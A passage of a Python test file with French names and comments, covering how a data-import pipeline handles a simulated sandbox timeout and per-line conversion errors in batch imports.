        def lines(chunk: list[Any]) -> list[tuple[Any, ...]]:
            self.calls += 1
            if self.calls == 2:
                raise jslt_sandbox.SandboxError("délai de calcul dépassé")
            return records(source, chunk, BUDGET)

        return lines


def test_cible_qui_evalue_a_sa_facon_meme_refus() -> None:
    target = EvaluatingTarget()
    done = transform(target, NUMBERED, read_example(DECL, _numbered(450)))
    assert done.evaluation_failure == "délai de calcul dépassé"
    assert not done.writable
    assert len(done.valid()) == 200  # le premier lot était valide : il n'est pas écrit
    assert imported_items(target, [], done, deletion_plan(target, [], done, ALL)) is None


def test_ligne_en_erreur_d_evaluation_seule_reste_un_import_partiel() -> None:
    """Une erreur d'évaluation propre à une ligne (conversion) n'est pas un lot en échec :
    l'import partiel du ticket e55c6b19 reste."""
    done = transform(FakeTarget(), TEMPLATE, read_example(DECL, CSV.replace(b"3\n", b"x\n")))
    assert done.evaluation_failure is None
    assert done.writable and not done.ok
